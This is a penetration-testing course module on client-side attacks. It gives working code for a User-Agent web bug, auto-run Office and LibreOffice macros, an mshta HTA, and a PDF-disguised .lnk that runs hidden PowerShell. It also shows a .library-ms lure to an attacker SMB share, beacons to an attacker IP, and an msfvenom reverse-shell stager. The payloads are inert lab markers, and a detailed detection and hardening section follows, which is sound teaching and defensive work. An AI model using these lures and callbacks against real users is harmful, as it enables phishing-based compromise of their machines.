# Client-Side Attacks

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 08 · Level 200 (OSCP)

> Official description: *Exploit vulnerabilities in web browsers, browser extensions, and client-side
> technologies to compromise user systems and gain access.*

Modules 05-07 attacked the **server**: you reached a daemon that was listening on the network and
abused the gap between what it meant to accept and what its sinks would do. A client-side attack
inverts the direction. The target here does not listen on any port you can reach — it is an analyst's
laptop, a developer's workstation, an accountant's PC behind NAT and a firewall. You cannot connect to
it, so you make **the user** do the connecting for you: you get a human to open a file, click a link,
or render a document, and the code runs in *their* session, as *their* user, from *inside* the
perimeter. On the OSCP exam and in real engagements this is how you reach the machines that enumeration
and port scanning can never touch.

A note on scope. OffSec's one-line description still mentions browsers and extensions, but the
practitioner reality the module teaches — and what you are graded on — is **delivery of a payload
through a document or a Windows file format that the user opens**: Office macros, HTML Applications
(HTA), and abused Windows shortcut/Library files, followed by a callback to infrastructure you control.
Browser memory-corruption exploits are a 300-level topic; cross-site scripting lived in Modules 06-07.
This module is about the most reliable client-side vector in modern engagements: **social engineering a
user into executing attacker-supplied code**, and — because you will spend your career on both sides of
this — the telemetry and hardening that stop it. The whole chain is **recon → craft → deliver →
execute → call back**, and the single sentence to keep is: *client-side execution is consent you
engineered, so every control that defends against it is about removing the user's ability to give that
consent by accident.*

Everything in this module is practised **only against a local victim VM you own**, with **inert marker
payloads** — a macro that writes a text file and pops `calc.exe`, never real malware. You never send a
document to a third party, a colleague, or any mailbox you do not control.

## Learning objectives

By the end of this module you should be able to:

1. **Perform client-side reconnaissance**: fingerprint a victim's browser, operating system, and
   installed client software from the telemetry a user's own request leaks (User-Agent, Office/Office
   document metadata, a tracking "web bug"), and explain why that recon shapes payload choice.
2. **Build and deliver a malicious Office macro** (VBA) that executes on document open, using Word/Excel
   where available and **LibreOffice Basic** as a fully local substitute, and understand the
   `AutoOpen`/`Document_Open` auto-exec entry points.
3. **Build and deliver an HTA payload** that runs through `mshta.exe`, and explain why HTA bypasses the
   browser sandbox and runs as a trusted local process.
4. **Weaponise Windows shortcut (`.lnk`) and Library (`.library-ms`) files** so that a double-click runs
   an arbitrary command, and explain why these formats are effective lures.
5. **Stand up callback infrastructure** (an HTTP listener and a netcat listener on your attacker host)
   and confirm end-to-end execution: the payload drops a marker on the victim and beacons back.
6. **Read the resulting telemetry** (Windows Security 4688, Sysmon Event ID 1/3/11, suspicious parent-
   child process trees) and apply the matching **defensive controls**: macro hardening via Group Policy,
   Attack Surface Reduction (ASR) rules, Mark-of-the-Web, email filtering, and logging.

## Background

### Why client-side, and the attacker's mental model

Server-side access requires a reachable, vulnerable service. Client-side access requires only a
reachable, *fallible human*. When external enumeration (Module 03) shows a hardened perimeter — a
single HTTPS port, patched, no low-hanging fruit — the path forward is almost always a user. The
classic engagement framing is a phishing scenario: you are given (or you discover) a role in the
organisation, you craft a pretext, and you deliver a file or link. The code executes as a normal
domain user on a workstation that sits *inside* the firewall, giving you a foothold from which the rest
of the course (privilege escalation, Modules 13-14; Active Directory, Modules 17-19) proceeds.

The chain has five stages. Each is a decision point:

```
  RECON            CRAFT              DELIVER            EXECUTE           CALL BACK
  +----------+     +------------+     +-----------+      +-----------+     +------------+
  | What OS? | --> | Pick a     | --> | Email,    | -->  | User opens| --> | Beacon /   |
  | Browser? |     | format the |     | web link, |      | it; auto- |     | marker +   |
  | Office?  |     | victim can |     | USB, chat |      | exec fires|     | shell to   |
  | Patched? |     | run        |     |           |      |           |     | your infra |
  +----------+     +------------+     +-----------+      +-----------+     +------------+
     |                   |                                                      |
     '--- the leak that  '--- macro / HTA / lnk / library -----------------------'
          tells you ----------------------------------- is chosen to match recon
```

If recon says the target runs Windows with Microsoft Office and macros are not centrally blocked, a
macro document is the highest-probability payload. If Office is locked down but the user has a browser
and can save files, an HTA or a `.library-ms`/`.lnk` lure is a better bet. Recon is not optional
decoration; **it is what makes the payload land.**

### Client-side reconnaissance: the user's request is a fingerprint

You usually cannot scan the victim, but the moment the user's software talks to infrastructure you
control, it volunteers a description of itself. The three leaks you will use:

- **The HTTP `User-Agent`.** Any browser request, any `Invoke-WebRequest`, any Office "fetch a linked
  image" carries a User-Agent string that names the OS build, the browser engine and version, and often
  the .NET or Office channel. A single pixel served from your host — a **web bug** — is enough to
  harvest it.
- **Office document metadata.** `.docx`/`.xlsx` are ZIP archives; `docProps/app.xml` records the Office
  application and build that last saved the file. If you can get *any* document from the target
  environment (an auto-reply attachment, a public template), it tells you the Office version to target.
- **Other request headers and behaviour.** `Accept-Language`, TLS fingerprint, and whether a linked
  remote resource is fetched at all (which reveals whether "download linked content" is enabled) all
  narrow the picture.

In the lab you will plant a web bug, have the victim VM browse to it, and read the User-Agent to
identify the OS and browser without ever scanning the VM.

### The payload formats

**Office VBA macros.** Microsoft Office embeds a full Visual Basic for Applications runtime. A document
can carry code that runs **automatically on open** via well-known entry points:

- In Word, a `Sub AutoOpen()` or `Sub Document_Open()` runs when the document opens.
- In Excel, `Sub Workbook_Open()` (in the `ThisWorkbook` object) runs when the workbook opens.
- The macro can call `Shell`, `CreateObject("WScript.Shell").Run`, or `CreateObject("Wscript.Shell")`
  to launch any process — `cmd.exe`, `powershell.exe`, `calc.exe`.

Macros are the archetypal client-side payload because VBA is powerful, ships on every Office install,
and users are trained to click **"Enable Content."** The modern mitigations (macros from the internet
blocked by default since 2022, see Detection) raise the bar but do not remove the technique — macros
delivered from trusted locations, or in file types that dodge Mark-of-the-Web, still run.

**HTA (HTML Application).** An `.hta` file is HTML plus script (`VBScript`/`JScript`) that Windows runs
with **`mshta.exe`**, a signed, trusted Microsoft binary. Crucially, `mshta` runs the content **outside
the browser's security sandbox** — it is a local application, so the script can instantiate
`WScript.Shell` and launch processes just like a macro. The lure is usually "download and run this
updater/report viewer," or an `<a href="payload.hta">` link. HTA is the go-to when Office is
unavailable or macros are blocked, because the only prerequisite is a Windows host and a user who runs
the file.

**Windows shortcut (`.lnk`) and Library (`.library-ms`) files.** These are the "no document needed"
family:

- A **`.lnk`** shortcut stores a target command line. You can craft a shortcut whose displayed icon is
  a PDF or folder but whose target is
  `powershell -w hidden -c <payload>`. Double-clicking runs the command. The icon and name are
  entirely attacker-controlled, so it masquerades as anything.
- A **`.library-ms`** file is a small XML descriptor for a Windows "Library" (like Documents or
  Pictures). It can point at a WebDAV/SMB/remote location; combined with a `.lnk` or a `searchConnector`
  inside, opening the library view can trigger retrieval and execution of a remote payload. It is
  effective because Explorer renders it as a benign-looking library and MotW handling on these formats
  has historically been weak.

### Why execution means "as the user, from inside"

When the payload fires, you are *the user*: their domain identity, their drive mappings, their network
position. There is no exploit of a memory bug — you were **invited in**. That is why the defensive half
of this module is about consent: strip the user's ability to approve code (macro policy), strip the
process's ability to spawn children (ASR), and make the invitation visible and logged (MotW,
Sysmon/4688). The attack and the defence are the same control viewed from two sides.

## Technique walkthroughs

> **Lab discipline.** Every command below runs against **your own local victim VM** and your own
> attacker host. All payloads are **inert markers**: they write a text file and pop `calc.exe`, or make
> a single HTTP beacon. Replace `MARKER`/`FLAG` strings as you like. Where a step needs Microsoft
> Office and you do not have a licence, the **LibreOffice** substitute is given and is sufficient to
> learn the technique.

### 1. Recon: harvest the victim's fingerprint with a web bug

On the attacker host, serve a directory and log requests. The victim browsing to it (Exercise 1) leaks
its identity:

```bash
# attacker (Kali): log every request, including headers, to stdout
python3 - <<'PY'
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        print("FROM", self.client_address[0], self.path)
        print("UA  ", self.headers.get("User-Agent"))
        self.send_response(200); self.send_header("Content-Type","image/gif")
        self.end_headers()
        # 1x1 transparent GIF (the "web bug")
        self.wfile.write(bytes.fromhex("47494638396101000100800000000000ffffff21f90401000000002c00000000010001000002024401003b"))
HTTPServer(("0.0.0.0",8000), H).serve_forever()
PY
```

```
# expected log when the victim renders the pixel:
FROM 192.168.56.20 /beacon.gif
UA   Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 ... Edg/120.0
#      ^ Windows 10 (NT 10.0), 64-bit, Edge 120 -> target Office/HTA on Win10 x64
```

The User-Agent alone tells you the OS family, bitness and browser. That is enough to decide: Windows →
a macro or HTA is viable.

### 2. An Office macro that drops a marker and pops calc

The VBA below is the inert teaching payload. It writes a marker file and launches `calc.exe` — proof of
arbitrary execution with no harm.

```vba
' Word: place in "ThisDocument", save as .docm (macro-enabled)
Sub AutoOpen()
    Dim fso As Object, f As Object
    Set fso = CreateObject("Scripting.FileSystemObject")
    Set f = fso.CreateTextFile("C:\Users\Public\pwned_marker.txt", True)
    f.WriteLine "FLAG-CLIENT-MACRO executed as " & Environ("USERNAME") & " at " & Now
    f.Close
    CreateObject("WScript.Shell").Run "calc.exe", 0, False
End Sub
Sub Document_Open()   ' belt and braces: fires in more open paths
    AutoOpen
End Sub
```

Save the document as **`.docm`** (macro-enabled). On the victim, opening it and clicking **Enable
Content** runs `AutoOpen`. Expected result: `C:\Users\Public\pwned_marker.txt` exists and a calculator
window appears.

**LibreOffice substitute (fully local, no licence).** LibreOffice Basic reaches the same Windows APIs
via `Shell`:

```basic
' Tools > Macros > Edit Macros, paste into the document's "Standard" module;
' bind to the "Open Document" event via Tools > Customize > Events (store in document).
Sub OnDocOpen
    Dim iFile As Integer
    iFile = FreeFile
    Open "C:\Users\Public\pwned_marker.txt" For Output As #iFile
    Print #iFile, "FLAG-CLIENT-MACRO executed at " & Now
    Close #iFile
    Shell("calc.exe")
End Sub
```

**Callback version.** To demonstrate stage five without a full reverse shell, have the macro beacon to
your HTTP listener from Step 1 so the fingerprint and "I ran" signal arrive together:

```vba
CreateObject("MSXML2.XMLHTTP").Open "GET", _
    "http://192.168.56.10:8000/cb?host=" & Environ("COMPUTERNAME"), False
```

In the real world this line would instead fetch and run a stager (a reverse shell to a netcat
listener). Keep the lab inert; understand that the *mechanism* — macro → spawn interpreter → connect
out — is identical.

### 3. An HTA payload run by mshta.exe

An HTA needs no Office at all. Save as `report.hta` and serve it from the attacker:

```html
<html><head><title>Quarterly Report</title>
<HTA:APPLICATION ID="rpt" APPLICATIONNAME="Report" WINDOWSTATE="minimize" />
</head>
<body>
<script language="VBScript">
  Dim sh : Set sh = CreateObject("WScript.Shell")
  Dim fso: Set fso = CreateObject("Scripting.FileSystemObject")
  Dim f  : Set f = fso.CreateTextFile("C:\Users\Public\pwned_marker.txt", True)
  f.WriteLine "FLAG-CLIENT-HTA executed by mshta at " & Now
  f.Close
  sh.Run "calc.exe", 0, False
  ' beacon:
  CreateObject("MSXML2.XMLHTTP").Open "GET", "http://192.168.56.10:8000/hta", False
  window.close
</script>
</body></html>
```

```bash
# attacker: host it (reuse the Step 1 server or a plain one)
python3 -m http.server 80
```

On the victim, browsing to `http://192.168.56.10/report.hta` and choosing **Open** launches
`mshta.exe`, which runs the VBScript as a local trusted process — marker written, calc spawned. Note the
parent process: `mshta.exe` with a child `calc.exe` is the exact tree a defender hunts for.

### 4. A malicious shortcut (.lnk)

A shortcut whose target is a PowerShell one-liner, with an innocuous icon. Build it on the victim (or on
any Windows host) with PowerShell:

```powershell
$cmd = "powershell -w hidden -c \"Set-Content C:\Users\Public\pwned_marker.txt 'FLAG-CLIENT-LNK'; calc.exe\""
$ws = New-Object -ComObject WScript.Shell
$lnk = $ws.CreateShortcut("$env:USERPROFILE\Desktop\Invoice.pdf.lnk")
$lnk.TargetPath = "C:\Windows\System32\cmd.exe"
$lnk.Arguments  = "/c $cmd"
$lnk.IconLocation = "C:\Program Files\...\AcroRd32.exe, 0"   # masquerade as a PDF
$lnk.Save()
```

Double-clicking `Invoice.pdf.lnk` runs the hidden PowerShell: marker written, calc spawned. The lure
works because Explorer hides the `.lnk` extension and shows only the PDF icon and the `Invoice.pdf`
name.

### 5. A Library file (.library-ms) lure

A `.library-ms` is XML that Explorer renders as a Library. Pointed at a remote (WebDAV/SMB) share you
control, opening it makes Explorer browse that location, where a staged `.lnk` or search connector can
run. Minimal descriptor:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <name>Documents</name>
  <isLibraryPinned>true</isLibraryPinned>
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\192.168.56.10\share</url>   <!-- attacker SMB/WebDAV -->
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

In the lab, point `<url>` at an SMB share on your **attacker host** (`impacket-smbserver share ./share
-smb2support`) holding a `.lnk` built as in Step 4. Opening the `.library-ms` browses your share;
double-clicking the staged shortcut runs the marker payload. This family is favoured because the
`.library-ms`/`.lnk` combination historically evaded Mark-of-the-Web prompts that would warn on a
`.docm` or `.hta`.

### 6. Put it together: recon-driven delivery

```
# 1. RECON: web bug -> User-Agent says Windows 10 x64, Edge. Office status unknown.
# 2. CRAFT: try the macro doc first (highest success if Office present + macros allowed);
#    keep the HTA ready as fallback if "Enable Content" never fires.
# 3. DELIVER: in the lab, place the file where the victim user opens it (web link / share).
# 4. EXECUTE: user opens -> AutoOpen / mshta / double-click fires.
# 5. CALL BACK: marker appears on victim; beacon hits your HTTP log; (real world: shell to nc).
# 6. DEFENDER SWITCH: now read the telemetry you just generated (Section: Detection).
```

## Tools reference

| Tool | Role | One-line example |
|------|------|------------------|
| `python3 -m http.server` / custom handler | Host payloads; harvest User-Agent (web bug) | `python3 -m http.server 80` |
| `impacket-smbserver` | Attacker SMB share for `.library-ms`/`.lnk` staging | `impacket-smbserver share ./share -smb2support` |
| `msfvenom` (reference only) | Generate real stagers in practice; **not used for live payloads here** | `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=.. -f hta-psh` |
| `nc` / `ncat` | Catch a callback/reverse shell on the attacker | `nc -lvnp 4444` |
| `olevba` (python-oletools) | *Defender/triage*: extract and read VBA from an Office file | `olevba suspicious.docm` |
| `exiftool` / `unzip` | Read Office doc metadata (recon) | `unzip -p doc.docx docProps/app.xml` |
| WScript.Shell / MSXML2.XMLHTTP | In-payload process launch and beacon | `CreateObject("WScript.Shell").Run "calc.exe"` |
| Sysmon (Sysinternals) | *Defender*: process/network/file telemetry on the victim | `sysmon -accepteula -i sysmon.xml` |

## Common pitfalls

- **No fingerprint, wrong payload.** Sending a macro doc to a macOS or Linux user, or an HTA to a host
  with `mshta` blocked, simply fails. Do recon first; let the User-Agent choose the format.
- **Macros silently blocked by MotW.** Since 2022, Office blocks macros in files marked as coming from
  the internet — the "Enable Content" button never appears; you get a red "SECURITY RISK" banner with no
  bypass. In the lab this is why you copy the file onto the VM locally (no MotW) to see the technique,
  and why you then *add* MotW to see the block. Do not conclude the macro is broken when it is policy.
- **Saving as `.docx` instead of `.docm`.** The `.docx` format cannot carry a macro; the VBA is
  silently dropped on save. Use `.docm` (or `.xlsm`).
- **Wrong auto-exec name.** `AutoOpen` is Word; `Workbook_Open` is Excel; `Auto_Open` (underscore) is an
  older Excel form. A mismatched entry point means the code is present but never runs.
- **HTA launched inside the browser sandbox.** If the browser *renders* the HTA as text instead of
  handing it to `mshta`, you saved it with the wrong MIME/extension or the user chose "Save" then opened
  in a text editor. The file must run via `mshta.exe` to escape the sandbox.
- **Beacon blocked outbound.** If your HTTP log stays empty, the victim's host firewall or your VM
  networking (host-only vs NAT) is dropping egress. Confirm the VM can reach the attacker IP with a
  manual request before blaming the payload.
- **Treating inert markers as "done."** Dropping `calc.exe` proves execution, not impact. Understand
  that the same primitive carries a real stager; your report must say "arbitrary code execution as
  `DOMAIN\user`," not "popped calc."
- **Testing on anything but your own VM.** A client-side payload is live code. Never open it, email it,
  or stage it anywhere but the isolated lab you own.

## Detection and mitigation

Client-side execution is *engineered consent*, so defence is about removing accidental consent and
making every stage loud. Map each control to the attack stage it breaks.

**Macro hardening (break stage 4 for Office).**
- **Block macros from the internet** (default since Office build 2022): Group Policy
  *User Configuration → Admin Templates → Microsoft Word/Excel → Security → Trust Center →
  "Block macros from running in Office files from the Internet" = Enabled.* This relies on
  Mark-of-the-Web, so enforce MotW (next).
- Set **"VBA Macro Notification Settings"** to *"Disable all except digitally signed macros"* or
  *"Disable all without notification"* for roles that never need macros.
- Disable legacy **Excel 4.0 (XLM) macros** (`Workbook.EnableMacroAnimations`-era is irrelevant; use the
  dedicated "Prevent Excel 4.0 macros" policy).

**Attack Surface Reduction (ASR) rules (break stage 4-5 generically).** Microsoft Defender ASR rules
stop the child-process and script behaviours these payloads rely on, by GUID:
- *Block all Office applications from creating child processes* — kills macro → `cmd`/`powershell`.
- *Block Win32 API calls from Office macros.*
- *Block process creations originating from PSExec and WMI commands.*
- *Block execution of potentially obfuscated scripts* and *Block JavaScript/VBScript from launching
  downloaded executable content* — hits HTA and script stagers.
  Deploy in **Audit** mode first (it logs without blocking), confirm no business breakage, then set
  **Block**.

**Mark-of-the-Web and attachment handling (break stage 3).** Ensure files from email/web carry the
`Zone.Identifier` MotW so Office/SmartScreen can gate them; do not let archive tools strip it. Block or
quarantine high-risk attachment types at the gateway: `.hta`, `.lnk`, `.iso`/`.img` (they hide MotW),
`.vbs`, `.js`, `.scr`, password-protected archives, and macro-enabled Office files from external
senders.

**Email and web controls (break stage 3).** Attachment sandboxing/detonation, SPF/DKIM/DMARC to cut
sender spoofing, external-sender banners, link rewriting/time-of-click checks, and user reporting
buttons. Remove the `mshta.exe`, `wscript.exe`, `cscript.exe` handlers or restrict them via WDAC/AppLocker
where the business does not need them.

**Application control (break stage 4-5).** WDAC or AppLocker in enforce mode prevents unsigned/unknown
binaries and scripts from running at all, neutralising dropped stagers regardless of delivery.

**Logging and detection (see every stage).** This is the half you generate in the lab, then hunt:
- **Windows Security 4688** (process creation, with command line auditing enabled) and **Sysmon Event
  ID 1** reveal the tell-tale parent-child trees: `WINWORD.EXE`/`EXCEL.EXE` → `cmd.exe`/`powershell.exe`,
  `mshta.exe` → `calc.exe`, `explorer.exe` → shortcut-spawned PowerShell.
- **Sysmon Event ID 11** (file create) catches the dropped marker/stager; **Event ID 3** (network
  connect) catches the beacon to attacker infrastructure; **Event ID 7/22** catch image loads and DNS.
- **PowerShell Script Block Logging (4104)** exposes hidden/encoded one-liners from `.lnk` targets.
- Hunt queries: Office or `mshta`/`wscript` with an unexpected child process; `powershell -w hidden
  -enc`; outbound connections from Office processes; file creation in `C:\Users\Public` by Office.
  These are exactly the artefacts your inert payloads produce, which is why practising the attack and
  building the detection are one exercise.

Relevant MITRE ATT&CK techniques: **T1566.001** (Spearphishing Attachment), **T1204.002/.001** (User
Execution: Malicious File/Link), **T1137.001** (Office Template Macros), **T1218.005** (Signed Binary
Proxy Execution: Mshta), **T1547/T1059.001** (PowerShell), **T1059.005** (Visual Basic).

## Key takeaways

- Client-side attacks reach hosts you cannot scan by making the **user** execute your code; the chain is
  **recon → craft → deliver → execute → call back**, and recon drives every later choice.
- The payload runs **as the user, from inside the perimeter** — no memory exploit, just engineered
  consent. That framing is why the defence is about *removing* consent.
- Office **VBA macros** (auto-exec via `AutoOpen`/`Workbook_Open`), **HTA** (run by trusted
  `mshta.exe`), and **`.lnk`/`.library-ms`** files are the three reliable Windows delivery formats; pick
  by what recon says the victim can run.
- LibreOffice Basic is a fully local, licence-free substitute for learning the macro technique.
- A single tell-tale **parent-child process tree** betrays every one of these techniques; macro policy,
  ASR rules, MotW/attachment controls and process-creation logging are the layered answer.
- Inert markers prove *execution*; always report the real meaning — arbitrary code execution as the
  logged-on user.

## Further reading

- MITRE ATT&CK: [T1566.001 Spearphishing Attachment](https://attack.mitre.org/techniques/T1566/001/),
  [T1204.002 User Execution: Malicious File](https://attack.mitre.org/techniques/T1204/002/),
  [T1218.005 Mshta](https://attack.mitre.org/techniques/T1218/005/),
  [T1137.001 Office Template Macros](https://attack.mitre.org/techniques/T1137/001/).
- Microsoft: *Macros from the internet are blocked by default in Office*
  (learn.microsoft.com/deployoffice/security/internet-macros-blocked).
- Microsoft: *Attack surface reduction rules reference*
  (learn.microsoft.com/defender-endpoint/attack-surface-reduction-rules-reference).
- Microsoft: *About Mark of the Web and Office* / *SmartScreen* documentation on learn.microsoft.com.
- Microsoft Sysinternals: *Sysmon* and the community *SwiftOnSecurity sysmon-config* baseline.
- python-oletools (`olevba`) documentation (github.com/decalage2/oletools) for defensive VBA triage.
- Microsoft: *HTML Applications (HTA)* and *mshta* reference on learn.microsoft.com.
